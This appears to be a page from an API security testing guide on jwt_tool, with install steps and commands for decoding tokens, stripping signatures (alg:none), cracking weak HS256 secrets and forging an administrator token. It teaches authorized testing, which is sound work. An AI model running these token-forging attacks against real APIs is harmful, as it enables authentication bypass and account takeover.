[Home](../README.md) / [API security](README.md) / API tools: test

# jwt_tool

| At a glance | |
|---|---|
| **What it does** | Reads, checks and changes JSON Web Tokens (JWT). |
| **Use it when** | The API uses a token that starts with `eyJ` |
| **You need** | Python 3 or Docker |

**Go to:** [Install](#install) · [Step by step](#step-by-step) · [Useful options](#useful-options) · [What to look for](#what-to-look-for) · [Tips](#tips)

## Install

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
```

The first run only creates its settings file. Run your command again after that.

## Step by step

1. **Read the token.** Check the user, role and expiry time:

```bash
python3 jwt_tool.py <TOKEN>
```

2. **Run the main checks against the API:**

```bash
python3 jwt_tool.py -t https://api.example.com/v1/users/me -rh "Authorization: Bearer <TOKEN>" -M pb
```

3. **Try a token without a signature:**

```bash
python3 jwt_tool.py <TOKEN> -X a
```

4. **Try to guess a weak secret.** This works for `HS256` tokens:

```bash
python3 jwt_tool.py <TOKEN> -C -d wordlist.txt
```

5. **If you find the secret, sign a changed token:**

```bash
python3 jwt_tool.py <TOKEN> -I -pc sub -pv administrator -S hs256 -p "<SECRET>"
```

6. Send the new token to the API and see whether it is accepted.

## Useful options

| Option | Meaning |
|---|---|
| `-T` | Change the token step by step |
| `-X a` | Remove the signature (`alg: none`) |
| `-X k -pk public.pem` | Algorithm confusion with the public key |
| `-V -pk public.pem` | Check the signature |
| `-np` | Do not use a proxy |

## What to look for

- A changed token that still works.
- Tokens that never expire, or still work after you log out.

## Tips

- By default it sends requests through a proxy on your computer, such as Burp. Add `-np` if none is running.
- The attacks are explained in [JWT attacks](../web-security/05-jwt.md).

---

Previous: [sj (Swagger Jacker)](10-sj.md) | Next: [OWASP ZAP](12-zap.md)
